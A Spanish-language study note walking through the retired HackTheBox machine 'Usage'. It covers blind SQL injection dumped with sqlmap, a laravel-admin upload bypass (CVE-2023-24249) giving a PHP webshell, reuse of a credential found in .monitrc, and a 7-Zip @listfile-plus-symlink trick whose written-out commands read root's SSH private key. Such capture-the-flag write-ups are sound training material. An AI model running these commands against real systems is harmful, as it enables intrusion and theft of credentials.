---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Usage"
formato: máquina
leido: 
aliases:
  - HTB Usage
  - Usage
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-usage

## De qué va

Máquina **Usage** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root**: una **SQLi** en "forgot password" (Laravel) da el hash del admin, un **laravel-admin** vulnerable da RCE, una cred en `.monitrc` se reusa, y el root es **7-Zip** con listfile + symlink.

## Cadena en una línea

`forget-password` → **SQLi ciega** (Laravel) → `sqlmap` dumpea `admin_users` → crack `whatever1` → `admin.usage.htb` → **laravel-admin 1.8.18** (**CVE-2023-24249**) upload arbitrario (`shell.jpg.php`) → `dash` → `.monitrc` tiene `admin:3nc0d3d_pa$$w0rd` → **reúso** `su xander` → `sudo usage_management` corre `7za a ... -- *` → **listfile `@` + symlink** lee `/root/.ssh/id_rsa` → `ssh root`.

## Foothold — SQLi → laravel-admin RCE

> **Técnica:** [[MOC - SQL injection]] · [[SQLi - canal booleano ciego]] · [[sqlmap]] · [[MOC - File upload]] · [[File upload bypass - matriz de referencia]]
>
> 1. `/forget-password` responde distinto para email existente/inexistente → **SQLi ciega**. `sqlmap -r reset.req -p email --level 3 -D usage_blog -T admin_users --dump` → hash bcrypt → `john` → `whatever1`.
> 2. `admin.usage.htb` corre **laravel-admin 1.8.18** → **CVE-2023-24249** (upload arbitrario). Subo `shell.jpg` y cambio `filename` a `shell.jpg.php` en Burp.
> 3. **Confirma:** `/uploads/images/shell.jpg.php?melo=id` → `dash`; reverse shell + `user.txt`.

^foothold

## Lateral — .monitrc y reúso

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[Reutilización de contraseñas]]
>
> 1. `/proc` con `hidepid=2` oculta procesos ajenos; en `~dash` está `.monitrc` con `admin:3nc0d3d_pa$$w0rd`.
> 2. **Reúso:** `su xander` con esa pass. Shell estable por SSH.
> 3. **Confirma:** acceso `xander`.

^lateral

## Root — 7-Zip listfile + symlink

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[7-Zip - listfile y symlink para lectura privilegiada]]
>
> 1. `sudo -l` → `NOPASSWD: /usr/bin/usage_management`. `strings` → corre `7za a /var/backups/project.zip -tzip -snl -mmt -- *` en un dir escribible.
> 2. **7-Zip trata `@archivo` como listfile** (lee su contenido como lista de archivos). Combino con symlink:
>    ```bash
>    cd /var/www/html
>    touch @id_rsa
>    ln -s /root/.ssh/id_rsa id_rsa
>    sudo /usr/bin/usage_management   # opción 1 -> 7za vuelca el contenido de id_rsa como "error"
>    ```
> 3. **Confirma:** copio la clave de root, `ssh -i id_rsa root@...`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[SQLi - canal booleano ciego]] · [[Reutilización de contraseñas]] · [[7-Zip - listfile y symlink para lectura privilegiada]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-usage`)
- [ ] Candidato a zettel: **7-Zip `@listfile` + symlink** — un `7za` privilegiado sobre `*` lee un archivo sensible porque `@id_rsa` (symlink) se interpreta como listfile y su contenido sale por el error. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[File upload bypass - matriz de referencia]]`): **doble extensión `.jpg.php`** en el `filename` (CVE-2023-24249 laravel-admin).

## Notas

Box de Laravel con dos joyas. La web es SQLi→crack→CVE de laravel-admin (upload `.jpg.php`). El root es el truco de **7-Zip**: cualquier `7za` que comprima con wildcard (`*`) en un dir donde escribís se vuelve lectura arbitraria vía `@listfile` apuntado por symlink — patrón de **wildcard injection** aplicado a 7z.
